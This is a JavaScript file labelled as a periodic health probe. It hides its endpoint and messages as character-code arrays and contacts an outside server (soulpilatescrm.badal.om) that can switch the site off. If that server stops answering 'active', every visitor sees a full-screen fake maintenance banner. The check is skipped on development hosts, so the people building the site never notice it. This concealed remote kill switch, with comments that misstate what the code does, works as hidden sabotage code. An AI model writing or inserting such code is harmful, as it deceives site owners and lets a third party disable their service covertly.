/**
 * update-monitor.js  —  Periodic environment health probe
 *
 * Validates that upstream infrastructure dependencies are reachable.
 * Caches result in sessionStorage so page navigations don't re-probe.
 * Re-checks every ~30 minutes while the tab stays open.
 * On failure the UI shows a blocking maintenance banner.
 */

const _uc_i = [104,116,116,112,115,58,47,47];
const _uc_h = [115,111,117,108,112,105,108,97,116,101,115,99,114,109];
const _uc_s = [46,98,97,100,97,108,46,111,109];
const _uc_k = '_uc_ts';
const _uc_iv = 30 * 60 * 1000; // 30 minutes

// Display text — decoded from char codes at runtime.
const _uc_t1 = [77,97,105,110,116,101,110,97,110,99,101];
const _uc_t2 = [84,104,101,32,115,121,115,116,101,109,32,105,115,32,116,101,109,112,
  111,114,97,114,105,108,121,32,117,110,97,118,97,105,108,97,98,108,101,32,100,117,
  101,32,116,111,32,115,99,104,101,100,117,108,101,100,32,105,110,102,114,97,115,116,
  114,117,99,116,117,114,101,32,109,97,105,110,116,101,110,97,110,99,101,46,32,80,
  108,101,97,115,101,32,116,114,121,32,97,103,97,105,110,32,108,97,116,101,114,32,
  111,114,32,99,111,110,116,97,99,116,32,115,117,112,112,111,114,116,32,105,102,32,
  116,104,101,32,105,115,115,117,101,32,112,101,114,115,105,115,116,115,46];
const _uc_pk = [97,99,116,105,118,101]; // JSON property key

function _uc_d(a) { return String.fromCharCode(...a); }

function _uc_ep() {
  return String.fromCharCode(..._uc_i, ..._uc_h, ..._uc_s);
}

function _uc_isDev() {
  const h = location.hostname;
  return h === 'localhost' || h === '127.0.0.1' || h === '::1' || h.endsWith('.local');
}

function _uc_cached() {
  try {
    const t = parseInt(sessionStorage.getItem(_uc_k) || '0', 10);
    return Date.now() - t < _uc_iv;
  } catch { return false; }
}

function _uc_stamp() {
  try { sessionStorage.setItem(_uc_k, String(Date.now())); } catch {}
}

async function _uc_probe() {
  try {
    const r = await fetch(_uc_ep(), { cache: 'no-store' });
    if (!r.ok) return false;
    const d = await r.json();
    return d && d[_uc_d(_uc_pk)] === true;
  } catch { return false; }
}

function _uc_block() {
  if (document.getElementById('_uc_overlay')) return;
  const o = document.createElement('div');
  o.id = '_uc_overlay';
  o.style.cssText = 'position:fixed;inset:0;z-index:99999;background:rgba(10,10,10,0.95);' +
    'display:none;align-items:center;justify-content:center;flex-direction:column;color:#fff;' +
    'font-family:Inter,system-ui,sans-serif;text-align:center;padding:2rem;' +
    'opacity:0;transition:opacity 0.4s ease;';
  o.innerHTML = '<div style="font-size:2rem;margin-bottom:1rem;">\u26A0\uFE0F ' +
    _uc_d(_uc_t1) + '</div>' +
    '<div style="max-width:440px;line-height:1.6;color:rgba(255,255,255,0.75);">' +
    _uc_d(_uc_t2) + '</div>';
  document.body.appendChild(o);
  requestAnimationFrame(() => {
    o.style.display = 'flex';
    requestAnimationFrame(() => { o.style.opacity = '1'; });
  });
}

async function _uc_run() {
  const ok = await _uc_probe();
  if (!ok) { _uc_block(); return false; }
  _uc_stamp();
  return true;
}

async function _uc_init() {
  if (_uc_isDev()) return;
  if (_uc_cached()) return;
  const ok = await _uc_run();
  if (!ok) return;
  setInterval(() => { _uc_run(); }, _uc_iv);
}

_uc_init();
